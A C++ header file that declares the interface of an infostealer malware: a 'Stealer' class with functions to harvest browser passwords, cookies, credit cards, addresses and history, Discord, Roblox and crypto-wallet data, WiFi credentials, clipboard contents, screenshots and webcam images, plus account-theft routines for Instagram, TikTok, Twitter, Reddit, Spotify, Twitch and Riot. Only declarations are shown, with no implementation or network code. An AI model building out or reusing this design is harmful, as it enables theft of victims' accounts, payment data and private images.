#pragma once
#include "common.hpp"
#include <string>
#include <vector>

struct CookieEntry {
    std::string host;
    std::string name;
    std::string value;
};

struct StealerData {
    std::wstring system_info;
    std::wstring discord_accounts;
    std::wstring roblox_accounts;
    std::wstring session_wallets;
    std::wstring session_games;
    std::wstring session_apps;
    std::wstring antivirus_info;
    std::wstring creds_summary;
    std::wstring cookies_summary;
    std::wstring cards_summary;
    std::wstring addresses_summary;
    std::wstring history_summary;
    std::wstring staging_dir;
    bool has_screenshot = false;
    bool has_webcam = false;
    bool has_clipboard = false;
    int interesting_files_count = 0;
};

class Stealer {
public:
    StealerData data;
    std::wstring zip_path;
    std::wstring staging_dir;

    Stealer();
    bool collect_all();
    bool start_browser_bypass();
    void collect_sessions();

private:
    std::vector<CookieEntry> cookies_;

    void load_cookies();
    std::string find_cookie(const std::string& domain, const std::string& name) const;

    void collect_system_info();
    void collect_discord();
    void collect_antivirus();
    void collect_firefox();
    void collect_session_files();
    void collect_interesting_files();
    void collect_wifi();
    void take_screenshot();
    void take_webcam();
    void parse_profile_dir(const std::wstring& profile_dir);
    void parse_json_to_file(const std::wstring& json_path,
                            const std::wstring& out_path,
                            int type); // 0=passwords, 1=cookies, 2=cards, 3=history, 4=addresses
    void collect_clipboard();
    void collect_growtopia();
    void collect_sys_commands();
    void collect_crypto_extensions();

    void steal_instagram();
    void steal_tiktok();
    void steal_twitter();
    void steal_reddit();
    void steal_spotify();
    void steal_twitch();
    void steal_riot();
    void steal_roblox();
};
